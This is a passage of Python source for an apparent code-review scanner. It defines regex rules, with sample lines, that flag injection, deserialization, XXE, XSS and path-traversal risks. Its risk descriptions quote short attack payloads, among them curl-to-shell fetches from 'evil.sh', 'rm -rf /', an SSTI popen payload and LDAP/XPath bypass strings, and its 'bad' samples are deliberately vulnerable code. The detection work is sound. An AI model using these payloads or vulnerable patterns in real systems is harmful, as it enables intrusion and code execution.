"""Pattern rules for risky code, written from an attacker's point of view.

Each rule describes one thing an attacker looks for: the sink they reach
(a shell, a SQL string, a deserializer, a template), the setting they abuse
(TLS checks off, debug consoles on, CI workflows that run untrusted code), or
the shortcut that weakens a defence (MD5 for passwords, `Math.random` tokens).

Rules match single added lines. That keeps them fast and predictable, but it
also means they can't see where a value came from. So every rule has a
confidence:

* ``high``: the line is a problem almost wherever it appears (for example
  ``verify=False`` or ``permissions: write-all``). Sam reports these directly.
* ``medium``: the line is dangerous only if attacker-controlled data reaches
  it. Sam hands these to the model as leads to verify against the code, and
  reports them directly only when no model is configured (``sam scan``).

Every rule carries sample lines that must match (``bad``) and must not
(``good``); the test suite checks all of them.
"""

from __future__ import annotations

import re
from dataclasses import dataclass, field

from ..diff import FilePatch, Hunk
from ..filters import glob_match

# --------------------------------------------------------------------- files
PY = ("*.py", "*.pyw")
JS = ("*.js", "*.jsx", "*.ts", "*.tsx", "*.mjs", "*.cjs", "*.vue", "*.svelte")
JAVA = ("*.java", "*.kt", "*.kts", "*.scala", "*.groovy")
GO = ("*.go",)
RB = ("*.rb", "*.erb", "*.rake")
PHP = ("*.php", "*.phtml")
CS = ("*.cs",)
C = ("*.c", "*.h", "*.cc", "*.cpp", "*.cxx", "*.hpp", "*.hh")
SH = ("*.sh", "*.bash", "*.zsh", "Makefile", "*.mk")
TEMPLATES = ("*.html", "*.htm", "*.jinja", "*.jinja2", "*.j2", "*.njk", "*.hbs", "*.handlebars", "*.ejs")
CODE = PY + JS + JAVA + GO + RB + PHP + CS + C
WORKFLOWS = (".github/workflows/*.yml", ".github/workflows/*.yaml", "action.yml", "action.yaml")
DOCKER = ("Dockerfile", "*.Dockerfile", "Dockerfile.*", "Containerfile", "*.containerfile")
K8S = ("*.yaml", "*.yml")
TF = ("*.tf", "*.tf.json", "*.hcl")
ANY: tuple[str, ...] = ()

TEST_PATH_RE = re.compile(
    r"(^|/)(tests?|spec|specs|__tests__|__mocks__|testdata|fixtures?|e2e|examples?|docs?_src|docs?|unittest|testutils?|testing)/"
    r"|(^|/)(test_[^/]*|[^/]*_test|conftest)\.py$"
    r"|\.(test|spec)\.[a-z]+$|_test\.go$|Test\.java$|Tests?\.cs$"
)
# Prose files mention risky settings without using them.
DOC_FILES = ("*.md", "*.rst", "*.txt", "*.adoc", "*.markdown", "CHANGELOG*", "HISTORY*", "NEWS*")
COMMENT_RE = re.compile(r"^\s*(#|//|/\*|\*|--|<!--|;|')")
SENSITIVE_WORDS = r"(?:passw|pwd|secret|token|api_?key|otp|nonce|salt|session|csrf|reset|signature|auth)"


@dataclass(frozen=True)
class Rule:
    id: str
    title: str
    severity: str  # critical | major | minor
    confidence: str  # high | medium
    cwe: str
    owasp: str
    files: tuple[str, ...]
    pattern: re.Pattern[str]
    risk: str  # what an attacker can do
    fix: str
    unless: re.Pattern[str] | None = None
    exclude_files: tuple[str, ...] = ()
    yaml_blocks: tuple[str, ...] = ()  # only inside these YAML keys (e.g. run, script)
    in_tests: bool = False  # also check test files
    # For YAML files only: the whole file must match this, when the whole file is known.
    # Keeps container settings from firing on app config that reuses a key like `privileged`.
    yaml_file_has: re.Pattern[str] | None = None
    # Skip the line when a nearby line (12 before, 2 after) matches: an opt-in setting guarding it, or a restore.
    near_unless: re.Pattern[str] | None = None
    bad: tuple[tuple[str, str], ...] = ()  # (filename, line) that must match
    good: tuple[tuple[str, str], ...] = ()  # (filename, line) that must not match
    origin: str = ""  # where a rule from a rule pack came from, e.g. an advisory ID

    def applies_to(self, path: str) -> bool:
        if any(glob_match(p, path) for p in self.exclude_files):
            return False
        if not self.files:
            return True
        name = path.rsplit("/", 1)[-1]
        return any(glob_match(p, path) or glob_match(p, name) for p in self.files)

    def matches(self, line: str) -> bool:
        if not self.pattern.search(line):
            return False
        return not (self.unless and self.unless.search(line))

    @property
    def reference(self) -> str:
        parts = [p for p in (self.cwe, self.owasp) if p]
        return " · ".join(parts)


@dataclass
class Hit:
    rule: Rule
    path: str
    line: int
    text: str
    note: str = ""
    extra_severity: str = ""  # overrides the rule's severity when set

    @property
    def severity(self) -> str:
        return self.extra_severity or self.rule.severity


# SQL statement shapes, in upper or lower case but not sentence case, so that
# prose such as f"Update the connection: {err}" doesn't look like SQL.
SQL_SHAPE = (
    r"(?-i:(?:SELECT|select)\b.*?\b(?:FROM|from)\b|(?:INSERT|insert)\s+(?:(?:OR|or)\s+\w+\s+)?(?:INTO|into)\b"
    r"|(?:UPDATE|update)\s+[\w.\"`{}]+\s+(?:SET|set)\b|(?:DELETE|delete)\s+(?:FROM|from)\b|(?:MERGE|merge)\s+(?:INTO|into)\b)"
)
# Schema migrations interpolate table and column names they define themselves.
MIGRATIONS = ("**/migrations/**", "**/alembic/**", "**/migrate/**")
# Every interpolated value is a table, column or alias name (or an escaped identifier):
# the schema, not user input. Values still need parameters, so a single other value breaks this.
SQL_IDENT_ONLY = r'''^(?=.*[$#]\{)(?!.*(?:["'`]\s*(?:\+|%|\.(?!\w+\())|\+\s*["'`]|\.format\(|\$[A-Za-z_]))(?:[^$#{]|\$(?!\{)|#(?!\{)|\{(?!\w)|[\$#]\{\s*(?:[\w.]*(?:[Tt]able|TABLE|[Cc]olumn|COLUMN|[Aa]lias|[Pp]refix|PREFIX|[Ss]chema|SCHEMA|[Ii]dentifier|[Ff]ield|[Ii]ndex)\w*(?:\(\))?|\w*(?:escape|quote)\w*\.?\w*\([^()]*\)|[A-Z][A-Z0-9_]{2,})\s*\})*$'''



def _re(p: str, flags: int = 0) -> re.Pattern[str]:
    return re.compile(p, flags)


# Request data in common frameworks: where attacker input enters.
REQ = (
    r"(?:request\.(?:args|form|values|json|data|files|cookies|headers|GET|POST|query_params|path_params|body|get_json)"
    r"|req\.(?:query|body|params|cookies|headers)|params\[|\$_(?:GET|POST|REQUEST|COOKIE|SERVER|FILES)"
    r"|r\.(?:URL\.Query|FormValue|PostFormValue)|ctx\.(?:query|request\.body|params))"
)

WEAK_HASH_USE = (
    r"(?:\b(?:md5|sha1)\s*\(|hashlib\.(?:md5|sha1)\b|\b(?:md5|sha1)\.(?:new|sum|create|digest|hexdigest|computehash|hashdata)\b"
    r"|digest::(?:md5|sha1)\b|createhash\(\s*[\"'](?:md5|sha1)|getinstance\(\s*[\"'](?:md5|sha-?1)\b|[\"'](?:md5|sha-?1)[\"']|digestutils\.(?:md5|sha1)"
    r"|\b(?:md5|sha1)(?:crypto)?(?:serviceprovider|managed)\b|\bmd5_|_md5\b|sha1_hex|md5_hex)"
)

RULES: list[Rule] = [
    # ------------------------------------------------------------ injection
    Rule(
        "py-shell-true", "Shell command built with shell=True", "major", "medium", "CWE-78", "A05:2025 Injection", PY,
        _re(r"\bsubprocess\.\w+\(.*\bshell\s*=\s*True"),
        "With `shell=True` the string goes through `/bin/sh`, so any attacker-controlled part can add `; rm -rf /` or `$(curl evil.sh | sh)`.",
        "Pass a list of arguments and drop `shell=True`, e.g. `subprocess.run([\"git\", \"log\", ref], check=True)`.",
        bad=(("a.py", "subprocess.run(f\"tar xf {name}\", shell=True)"),),
        good=(("a.py", "subprocess.run([\"tar\", \"xf\", name])"),),
    ),
    Rule(
        "py-os-system", "Shell command built from a variable", "major", "medium", "CWE-78", "A05:2025 Injection", PY,
        _re(r"\bos\.(?:system|popen|popen2|popen3)\s*\(\s*(?:f[\"']|[A-Za-z_]|[\"'][^\"']*[\"']\s*(?:%|\+|\.format))"),
        "`os.system` and `os.popen` run the string in a shell; an attacker who controls part of it runs their own commands.",
        "Use `subprocess.run([...])` with a list of arguments, and validate anything that must be a file name or flag.",
        bad=(("a.py", "os.system(\"ping -c 1 \" + host)"), ("a.py", "os.system(f\"convert {src} out.png\")"), ("a.py", "os.popen(cmd)")),
        good=(("a.py", "os.system(\"clear\")"),),
    ),
    Rule(
        "eval-exec", "Dynamic code execution", "major", "medium", "CWE-94", "A05:2025 Injection", PY + JS + RB + PHP,
        _re(r"(?<![\w.$])(?:eval|exec|execfile|instance_eval|class_eval|create_function)\s*\(|\bnew\s+Function\s*\("),
        "If any part of the evaluated string comes from a user, file or network, the attacker runs arbitrary code in your process.",
        "Remove the eval. Parse data with `json`/`ast.literal_eval`, or map allowed names to functions explicitly.",
        unless=_re(r"literal_eval|\.eval\(|evaluate\(|exec\(\s*\)|\bexecSync\b|re\.exec|\.exec\(|\bawait\s+exec\(|(?:async|function|def)\s+exec\("
                   r"|\bexec\(\s*\w+\s*:\s*\w|(?<![\w.$])(?:eval|exec)\(\s*([\"'])[^\"'`{$]*\1\s*\)"),
        bad=(("a.py", "result = eval(expr)"), ("a.js", "const f = new Function('a', body)"), ("a.php", "eval($code);")),
        good=(("a.py", "model.eval()"), ("a.py", "ast.literal_eval(text)"), ("a.js", "regex.exec(s)")),
    ),
    Rule(
        "sql-string-build", "SQL query built from a string", "major", "medium", "CWE-89", "A05:2025 Injection", CODE,
        _re(
            r"(?:\.(?:execute|executemany|executescript|raw|query|queryRaw|\$queryRawUnsafe|\$executeRawUnsafe|executeQuery|executeUpdate|prepareStatement|exec|Exec|Query|QueryRow|QueryContext|ExecContext|where|find_by_sql|createQuery|createNativeQuery)\s*\(\s*"
            r"(?:f[\"']|`[^`]*\$\{|(?:\"(?:[^\"\\]|\\.)*\"|'(?:[^'\\]|\\.)*')\s*(?:%\s*[\w(]|\+\s*\w|\.format\()|\"[^\"]*#\{|\$\"|fmt\.Sprintf\())"
            r"|\btext\(\s*f[\"']"
            # f-strings and str.format templates whose text is SQL. Escaped quotes (\') stay inside the string.
            r"|f\"\s*" + SQL_SHAPE + r"(?:[^\"\\]|\\.)*\{|f'\s*" + SQL_SHAPE + r"(?:[^'\\]|\\.)*\{"
            r"|\"\s*" + SQL_SHAPE + r"[^\"]*'\{\w*\}'"
            r"|fmt\.Sprintf\(\s*[\"`]\s*" + SQL_SHAPE + r"[^\"`]*%[sv]"
            r"|(?:mysql_query|mysqli_query|pg_query)\s*\([^)]*\$_(?:GET|POST|REQUEST|COOKIE)",
            re.IGNORECASE,
        ),
        "An attacker who controls an interpolated value can close the quote and add their own SQL: read other users' data, bypass login, or drop tables (sqlmap automates this).",
        "Use parameters: `cur.execute(\"SELECT * FROM t WHERE id = %s\", (id,))`, `db.query('... WHERE id = $1', [id])`, `PreparedStatement.setString`. Table or column names must come from an allow-list.",
        unless=_re(r"\b(?:sql\.Identifier|quote_ident|escape_identifier)\b|" + SQL_IDENT_ONLY),
        exclude_files=MIGRATIONS,
        bad=(
            ("a.py", "cur.execute(f\"SELECT * FROM users WHERE name = '{name}'\")"),
            ("a.py", "cursor.execute(\"DELETE FROM t WHERE id = %s\" % uid)"),
            ("a.js", "await db.query(`SELECT * FROM users WHERE id = ${req.params.id}`)"),
            ("a.java", "stmt.executeQuery(\"SELECT * FROM users WHERE id = \" + id);"),
            ("a.rb", "User.where(\"name = '#{params[:name]}'\")"),
            ("a.php", "mysqli_query($conn, \"SELECT * FROM u WHERE id=\" . $_GET['id']);"),
            ("a.go", "db.Query(fmt.Sprintf(\"SELECT * FROM t WHERE id=%s\", id))"),
        ),
        good=(
            ("a.py", "cur.execute(\"SELECT * FROM users WHERE name = %s\", (name,))"),
            ("a.js", "await db.query('SELECT * FROM users WHERE id = $1', [id])"),
        ),
    ),
    Rule(
        "sql-string-concat", "SQL text joined with a variable", "major", "medium", "CWE-89", "A05:2025 Injection", CODE,
        _re(
            r"[\"'`]\s*(?i:SELECT\s+(?:DISTINCT\s+)?[\w.*`\"\[\]()]+(?:\s*,\s*[\w.*`\"\[\]()]+)*\s+FROM\s|INSERT\s+INTO\b|UPDATE\s+\w+\s+SET\b|DELETE\s+FROM\b)"
            r"(?:[^`\n]*\$\{|[^\n]*[\"']\s*(?:\+|\.)\s*\$?[A-Za-z_(]|[^\"]*#\{|[^\"']*'\$[A-Za-z_]|[^\"]*\$[A-Za-z_]\w*[^\"]*\")"
        ),
        "The query text is assembled from variables. If any of them comes from a user, they can rewrite the query (SQL injection).",
        "Keep the SQL constant and pass values as bound parameters.",
        unless=_re(r"\$\d|\?|%s|:\w+\b(?!//)|" + SQL_IDENT_ONLY),
        exclude_files=MIGRATIONS,
        bad=(
            ("a.php", "$query  = \"SELECT first_name FROM users WHERE user_id = '$id';\";"),
            ("a.java", "String q = \"SELECT * FROM users WHERE name = '\" + name + \"'\";"),
            ("a.ts", "const q = `SELECT * FROM Products WHERE name LIKE '%${criteria}%'`"),
        ),
        good=(("a.js", "const q = 'SELECT * FROM users WHERE id = $1'"), ("a.py", "msg = \"Select a file from the list\" + name")),
    ),
    Rule(
        "php-shell-variable", "Shell command joined with a variable", "major", "medium", "CWE-78", "A05:2025 Injection", PHP,
        _re(r"\b(?:system|exec|shell_exec|passthru|popen|proc_open)\s*\([^;]*(?:\.\s*\$\w+|\"[^\"]*\$\w+)"),
        "If the variable holds user input, `; cat /etc/passwd` or `$(...)` in it runs on the server.",
        "Quote each argument with `escapeshellarg()`, or avoid the shell entirely.",
        unless=_re(r"escapeshellarg|escapeshellcmd"),
        bad=(("a.php", "$cmd = shell_exec( 'ping  -c 4 ' . $target );"),),
        good=(("a.php", "$cmd = shell_exec('ping -c 4 ' . escapeshellarg($target));"),),
    ),
    Rule(
        "js-command-injection", "Shell command built from a string", "major", "medium", "CWE-78", "A05:2025 Injection", JS,
        _re(r"\b(?:exec|execSync|spawnSync|spawn)\s*\(\s*(?:`[^`]*\$\{|[\"'][^\"']*[\"']\s*\+|\w+\s*\+)|\bshell\s*:\s*true"),
        "`child_process.exec` runs a shell; interpolating user input lets an attacker append `; curl evil | sh`.",
        "Use `execFile`/`spawn` with an argument array and no shell.",
        bad=(("a.js", "exec(`git clone ${repoUrl}`)"), ("a.ts", "spawn('sh', ['-c', cmd], { shell: true })"), ("a.js", "execSync(\"ls \" + dir)")),
        good=(("a.js", "execFile('git', ['clone', repoUrl])"),),
    ),
    Rule(
        "go-shell", "Command run through a shell", "major", "medium", "CWE-78", "A05:2025 Injection", GO,
        _re(r"exec\.Command(?:Context)?\([^)]*\"(?:/bin/)?(?:sh|bash|cmd(?:\.exe)?)\"\s*,\s*\"(?:-c|/c)\""),
        "Running `sh -c` with a built string lets anyone who controls part of it run their own commands.",
        "Call the program directly: `exec.Command(\"git\", \"log\", ref)`.",
        bad=(("a.go", "exec.Command(\"sh\", \"-c\", \"tar xf \"+name)"),),
        good=(("a.go", "exec.Command(\"tar\", \"xf\", name)"),),
    ),
    Rule(
        "php-command-exec", "Shell or code execution with request data", "critical", "high", "CWE-78", "A05:2025 Injection", PHP,
        _re(r"\b(?:system|exec|shell_exec|passthru|popen|proc_open|assert|eval)\s*\([^)]*\$_(?:GET|POST|REQUEST|COOKIE)"),
        "Request parameters go straight into a shell or `eval`: this is remote code execution.",
        "Never pass request data to these functions. Use `escapeshellarg` at minimum, better an allow-list of values.",
        bad=(("a.php", "system('ping ' . $_GET['ip']);"),),
        good=(("a.php", "system('ping ' . escapeshellarg($ip));"),),
    ),
    Rule(
        "ruby-dynamic-call", "Method or class chosen by request parameters", "major", "medium", "CWE-470", "A05:2025 Injection", RB,
        _re(r"\.(?:send|public_send|constantize|safe_constantize)\(\s*params|(?:instance|class)_eval\(?\s*params|`[^`]*#\{params"),
        "Letting `params` pick a method or class lets an attacker call anything on the object, including `system`.",
        "Map allowed values to methods with a hash, and reject the rest.",
        bad=(("a.rb", "obj.send(params[:action])"), ("a.rb", "klass = Object.const_get(x).send(params[:m])")),
        good=(("a.rb", "obj.public_send(:name)"),),
    ),
    Rule(
        "nosql-injection", "Query built directly from request data", "major", "medium", "CWE-943", "A05:2025 Injection", JS + PY,
        _re(r"\.(?:find|findOne|find_one|update\w*|delete\w*|remove|count\w*|aggregate)\(\s*(?:req\.(?:body|query|params)|request\.(?:json|args|form|get_json\(\)))\s*[,)]|\$where"),
        "Passing a request object as a MongoDB filter lets an attacker send operators like `{\"$ne\": null}` to log in without a password or dump a collection.",
        "Build the filter from specific, type-checked fields: `{ email: String(req.body.email) }`.",
        bad=(("a.js", "User.findOne(req.body)"), ("a.py", "db.users.find_one(request.json)"), ("a.js", "db.c.find({ $where: 'this.a == ' + x })")),
        good=(("a.js", "User.findOne({ email: String(req.body.email) })"), ("a.ts", "await service.deleteMany(req.body);")),
        unless=_re(r"\b\w*[Ss]ervice\.\w+\(\s*req"),
    ),
    Rule(
        "ldap-injection", "LDAP filter built from a variable", "major", "medium", "CWE-90", "A05:2025 Injection", CODE,
        _re(
            r"(?:f[\"'](?:[^\"'\\]|\\.)*|`[^`]*)\((?:uid|cn|sn|mail|objectclass|samaccountname|userprincipalname|memberof|member|givenname|ou)=(?:\{|\$\{)"
            r"|[\"'][^\"'\n]*\((?:uid|cn|sn|mail|objectclass|samaccountname|userprincipalname|memberof|member|givenname|ou)=[\"']\s*(?:\+|\.)\s*\$?\w"
            r"|[\"'][^\"'\n]*\((?:uid|cn|sn|mail|samaccountname|userprincipalname|memberof|member|givenname|ou)=(?:%s|\{\}|\{\w+\}|\$\w)",
            re.IGNORECASE,
        ),
        "Characters like `*`, `(`, `)` and `|` in the value change the filter: `*)(uid=*` lists every account, and a login filter can be bypassed.",
        "Escape the value first (`ldap3.utils.conv.escape_filter_chars`, `ldap.filter.escape_filter_chars`, Spring `LdapEncoder.filterEncode`, PHP `ldap_escape`).",
        unless=_re(r"escape_filter_chars|filter_format|filterEncode|ldap_escape|LdapQueryBuilder|escapeLDAPSearchFilter"),
        bad=(
            ("a.py", "filter = f'(&(objectclass=person)(uid={username}))'"),
            ("a.java", "String filter = \"(uid=\" + user + \")\";"),
            ("a.php", "$filter = \"(uid=$user)\";"),
        ),
        good=(
            ("a.py", "filter = f'(uid={escape_filter_chars(username)})'"),
            ("a.py", "return f\"Node(id={self.id})\""),
        ),
    ),
    Rule(
        "xpath-injection", "XPath query built from a variable", "major", "medium", "CWE-643", "A05:2025 Injection", CODE,
        _re(
            r"(?:f[\"'](?:[^\"'\\]|\\.)*|`[^`]*)\[@[\w:-]+\s*=\s*\\?[\"']?(?:\{|\$\{)"
            r"|[\"'][^\"'\n]*\[@[\w:-]+\s*=\s*\\?[\"']?[\"']\s*(?:\+|\.)\s*\$?\w"
            r"|(?:\.xpath|XPath|selectNodes|selectSingleNode|xpath\.(?:evaluate|compile))\(\s*(?:f[\"']|`[^`]*\$\{|[\"'][^\"'\n]*[\"']\s*(?:\+|%|\.format\())"
        ),
        "A quote in the value ends the string, and `' or '1'='1` returns every node: other users' records, or a login check that always passes.",
        "Pass the value as an XPath variable (`root.xpath('//u[@name=$n]', n=name)` in lxml, `XPathVariableResolver` in Java) instead of building the expression.",
        unless=_re(r"XPathVariableResolver|setXPathVariableResolver"),
        bad=(
            ("a.py", "query = f\"/Employees/Employee[@emplid='{emp_id}']\""),
            ("a.java", "String expr = \"/users/user[@name='\" + name + \"']\";"),
            ("a.js", "const nodes = xpath.select(`//user[@name='${name}']`, doc)"),
        ),
        good=(("a.py", "root.xpath(\"//user[@name=$n]\", n=name)"), ("a.py", "q = f\"[{x}]\"")),
    ),
    Rule(
        "ssti", "Template rendered from a dynamic string", "critical", "medium", "CWE-1336", "A05:2025 Injection", PY + JS + RB + JAVA,
        _re(r"(?<!def )render_template_string\(\s*(?![\"'])|render_template_string\(\s*f[\"']|Template\(\s*(?:f[\"']|request|req\.)|(?:ejs|pug|nunjucks|handlebars|Handlebars)\.(?:render|compile)\(\s*req\.|ERB\.new\(\s*params"),
        "If users control the template text (not just its variables), they can run code on the server: `{{ cycler.__init__.__globals__.os.popen('id').read() }}`.",
        "Keep templates as fixed files and pass user data only as variables.",
        bad=(("a.py", "return render_template_string(page)"), ("a.py", "render_template_string(f\"<h1>{name}</h1>\")")),
        good=(("a.py", "return render_template_string(\"<h1>{{ name }}</h1>\", name=name)"),),
    ),
    # ------------------------------------------------------- deserialization
    Rule(
        "unsafe-deserialization", "Unsafe deserialization", "critical", "medium", "CWE-502", "A08:2025 Software or Data Integrity Failures", CODE,
        _re(
            r"\b(?:pickle|cPickle|_pickle|dill|shelve|jsonpickle|marshal)\.(?:loads?|Unpickler|decode|open)\b|\bjoblib\.load\(|torch\.load\((?![^)]*weights_only\s*=\s*True)"
            r"|\bnew\s+ObjectInputStream\(|\bXMLDecoder\(|\bBinaryFormatter\b|\bNetDataContractSerializer\b|\bLosFormatter\b|\bSoapFormatter\b"
            r"|TypeNameHandling\s*=\s*TypeNameHandling\.(?:All|Auto|Objects|Arrays)|\bMarshal\.load\b|\bunserialize\s*\(|node-serialize|\bYAML\.unsafe_load\b"
            r"|\bXStream\(\)|enableDefaultTyping\(|activateDefaultTyping\("
        ),
        "Deserializing attacker-supplied bytes with these formats runs code during loading. Gadget-chain tools (ysoserial for Java, ysoserial.net for .NET, simple `__reduce__` payloads for pickle) make this a one-line exploit.",
        "Use a data-only format (JSON) for anything that crosses a trust boundary, or sign the data and verify before loading. For PyTorch use `weights_only=True`.",
        bad=(
            ("a.py", "obj = pickle.loads(request.data)"),
            ("a.java", "ObjectInputStream in = new ObjectInputStream(socket.getInputStream());"),
            ("a.cs", "var f = new BinaryFormatter();"),
            ("a.php", "$o = unserialize($_COOKIE['cart']);"),
            ("a.py", "state = torch.load(path)"),
        ),
        good=(("a.py", "state = torch.load(path, weights_only=True)"), ("a.py", "data = json.loads(body)")),
    ),
    Rule(
        "yaml-unsafe-load", "YAML loaded with an unsafe loader", "major", "high", "CWE-502", "A08:2025 Software or Data Integrity Failures", PY + RB,
        _re(r"\byaml\.(?:load|load_all)\((?!.*Loader\s*=\s*(?:yaml\.)?(?:C?SafeLoader|BaseLoader))|\byaml\.unsafe_load\(|\bYAML\.load\((?!.*permitted_classes)"),
        "PyYAML's full and unsafe loaders build arbitrary Python objects, so a crafted YAML file runs code (`!!python/object/apply:os.system`).",
        "Use `yaml.safe_load(...)` (or `Loader=yaml.SafeLoader`).",
        # A project's own loader class (UniqueKeyLoader, _YAML_LOADER) is usually a
        # SafeLoader subclass; only the stock unsafe loaders are certain.
        unless=_re(r"(?:Loader\s*=\s*|,\s*)(?!(?:yaml\.)?(?:Full|Unsafe)?Loader\b)[A-Za-z_][\w.]*(?i:loader)\b"),
        bad=(("a.py", "cfg = yaml.load(f, Loader=yaml.FullLoader)"), ("a.py", "yaml.unsafe_load(text)")),
        good=(("a.py", "cfg = yaml.safe_load(f)"), ("a.py", "yaml.load(f, Loader=yaml.SafeLoader)")),
    ),
    Rule(
        "xxe", "XML parser that resolves external entities", "major", "high", "CWE-611", "A02:2025 Security Misconfiguration", CODE,
        _re(r"resolve_entities\s*=\s*True|feature_external_[gp]es\s*,\s*True|no_network\s*=\s*False|noent\s*:\s*true|XMLConstants\.ACCESS_EXTERNAL_DTD\s*,\s*\"all\"|setExpandEntityReferences\(\s*true|LIBXML_NOENT|DtdProcessing\s*=\s*DtdProcessing\.Parse"),
        "With external entities on, an XML upload can read local files (`file:///etc/passwd`) or make the server call internal URLs.",
        "Turn entity resolution off, or parse with `defusedxml` in Python.",
        bad=(("a.py", "parser = etree.XMLParser(resolve_entities=True)"), ("a.js", "libxmljs.parseXml(xml, { noent: true })"), ("a.php", "$doc->loadXML($xml, LIBXML_NOENT);")),
        good=(("a.py", "parser = etree.XMLParser(resolve_entities=False)"),),
    ),
    # --------------------------------------------------------------------- xss
    Rule(
        "xss-dom-sink", "HTML written from a variable", "major", "medium", "CWE-79", "A05:2025 Injection", JS + TEMPLATES,
        _re(r"\.(?:innerHTML|outerHTML)\s*[+]?=(?!\s*[\"'`][^$]*[\"'`]\s*;?\s*$)|\binsertAdjacentHTML\(|\bdocument\.write(?:ln)?\(|dangerouslySetInnerHTML|\bv-html\b|bypassSecurityTrust(?:Html|Script|Url|ResourceUrl|Style)\(|\$\(\s*[\w.]+\s*\)\.html\(\s*[\w.]|\{\{\{[^}]+\}\}\}"),
        "Writing untrusted text as HTML lets an attacker inject `<img src=x onerror=...>` and run script as the logged-in user (stealing sessions, acting as them).",
        "Use `textContent` or let the framework escape it; if HTML is really needed, sanitize with DOMPurify first.",
        unless=_re(r"DOMPurify\.sanitize|sanitizeHtml\(|\.innerHTML\s*=\s*[\"'`]{2}|\.innerHTML\s*=\s*`(?:[^`$]|\$\{\s*(?:locale|i18n\.t|I18n\.t|t|__|gettext)\(\s*[\"'][^\"'`]+[\"']\s*\)\s*\})*`"),
        # Plain-text templates (emails, chat messages) are not HTML.
        exclude_files=("**/*.text.*", "**/*.txt.*", "*.text.*", "*.txt.*"),
        bad=(("a.js", "el.innerHTML = comment.text;"), ("a.jsx", "<div dangerouslySetInnerHTML={{ __html: bio }} />"), ("a.vue", "<p v-html=\"msg\"></p>")),
        good=(("a.js", "el.textContent = comment.text;"), ("a.js", "el.innerHTML = '';"), ("a.js", "el.innerHTML = DOMPurify.sanitize(html);")),
    ),
    Rule(
        "xss-server-template", "Template output marked safe or unescaped", "major", "medium", "CWE-79", "A05:2025 Injection", PY + RB + GO + TEMPLATES + JAVA,
        _re(r"\bmark_safe\(|\|\s*safe\b|\{%\s*autoescape\s+(?:off|false)|autoescape\s*=\s*False|\bMarkup\(\s*(?:f[\"']|[a-z_])|\.html_safe\b|\braw\(\s*[a-z@]|<%==|\btemplate\.(?:HTML|JS|URL)\(\s*[a-zA-Z_]|th:utext|escapeXml\s*=\s*\"false\""),
        "Turning escaping off for a value that users can influence lets them inject script into everyone's page.",
        "Keep autoescaping on; build safe HTML with the framework's helpers (`format_html`, `content_tag`).",
        # Constants, already-sanitized values and developer-written help text are not user input.
        unless=_re(r"\|\s*(?:dump|tojson|json|to_json)\s*\|\s*safe|\btojson\b|[\"'][^\"'#{]*[\"']\s*\.html_safe\b|\bsanitiz\w*\s*\.html_safe\b|\bhelp_text\s*\|\s*safe|\bmark_safe\(\s*[\"'][^\"'%{]*[\"']\s*\)"),
        bad=(("a.py", "return mark_safe(user.bio)"), ("a.erb", "<%= @page.body.html_safe %>"), ("page.html", "<p>{{ comment | safe }}</p>"), ("a.go", "return template.HTML(input)")),
        good=(("a.py", "return format_html('<b>{}</b>', name)"), ("a.rb", 'end: "</span>".html_safe,'), ("a.rb", "return sanitized.html_safe if sanitized")),
    ),
    Rule(
        "php-echo-request", "Request data echoed into the page", "major", "high", "CWE-79", "A05:2025 Injection", PHP,
        _re(r"\b(?:echo|print)\s*\(?[^;]*\$_(?:GET|POST|REQUEST|COOKIE|SERVER\[['\"](?:PHP_SELF|REQUEST_URI|QUERY_STRING))"),
        "Reflected XSS: a link with script in the parameter runs in the victim's browser.",
        "Wrap output in `htmlspecialchars($v, ENT_QUOTES, 'UTF-8')`.",
        unless=_re(r"htmlspecialchars|htmlentities|intval\(|\(int\)"),
        bad=(("a.php", "echo \"Hello \" . $_GET['name'];"),),
        good=(("a.php", "echo htmlspecialchars($_GET['name'], ENT_QUOTES, 'UTF-8');"),),
    ),
    # -------------------------------------------------- path, ssrf, redirect
    Rule(
        "path-from-request", "File path built from request data", "major", "medium", "CWE-22", "A01:2025 Broken Access Control", CODE,
        _re(r"(?:\bopen|send_file|send_from_directory|FileResponse|sendFile|readFile\w*|createReadStream|os\.path\.join|path\.join|path\.resolve|File(?:InputStream)?|Paths\.get|(?<![\w.:$])(?:include|require)(?:_once)?\b(?![?!_])|file_get_contents|fopen|unlink|os\.remove)\s*\(?[^;\n]*" + REQ),
        "`../../etc/passwd` (or an absolute path) in the parameter reads or overwrites files outside the intended folder. In PHP `include` it can also run remote code.",
        "Resolve the path and check it stays under the base directory (`os.path.realpath` + `commonpath`, `path.resolve` + `startsWith`), or map IDs to files server-side. Use `werkzeug.utils.secure_filename` for uploads.",
        unless=_re(r"secure_filename|basename\("),
        bad=(("a.py", "return send_file(os.path.join(UPLOADS, request.args['f']))"), ("a.js", "res.sendFile(path.join(__dirname, req.query.file))"), ("a.php", "include($_GET['page'] . '.php');")),
        good=(("a.py", "return send_file(os.path.join(UPLOADS, secure_filename(request.args['f'])))"),),
    ),
    Rule(
        "archive-extract", "Archive extracted without checking entry paths", "major", "medium", "CWE-22", "A01:2025 Broken Access Control", PY + JAVA + GO + JS,
        _re(r"\.extractall\((?![^)]*filter\s*=)|\bZipEntry\b.*getName\(\)|\.extract\(\s*\w+\s*,|unzipper\.Extract|adm-zip.*extractAllTo"
            r"|filepath\.Join\([^)\n]*\b(?:header|hdr|entry|zf|zipFile|tarHeader|f|file)\.Name\b(?!\s*\()"),
        "A crafted archive with `../../` entry names (\"zip slip\") writes files anywhere the process can, such as overwriting code or cron jobs.",
        "In Python 3.12+ pass `filter=\"data\"` to `tarfile.extractall`; otherwise check each member's resolved path stays inside the target folder.",
        unless=_re(r"filepath\.IsLocal|SecureJoin|filepath\.Base\(|filter\s*=\s*[\"'](?:data|tar)"),
        bad=(("a.py", "tar.extractall(dest)"), ("a.go", "target := filepath.Join(dest, header.Name)")),
        good=(("a.py", "tar.extractall(dest, filter=\"data\")"), ("a.go", "info, _ := f.Stat(); p := filepath.Join(dir, info.Name())")),
    ),
    Rule(
        "path-prefix-check", "Folder check that compares strings, not paths", "minor", "medium", "CWE-22", "A01:2025 Broken Access Control", PY + JS + JAVA + GO,
        _re(r"os\.path\.commonprefix\(|(?:realpath|abspath|resolve|normpath|normalize|Abs|Clean)\([^\n]*\)\s*\)?\.(?:startswith|startsWith)\(\s*[\w.]+\s*\)|strings\.HasPrefix\(\s*filepath\.(?:Clean|Abs|Join)\("),
        "`/srv/data2/secret` starts with `/srv/data`, so a plain string prefix check lets a path escape into a sibling folder. `os.path.commonprefix` compares characters, not path parts.",
        "Compare path parts: `os.path.commonpath([base, p]) == base`, `Path(p).is_relative_to(base)`, or add the separator (`p.startswith(base + os.sep)`, `filepath.Rel`).",
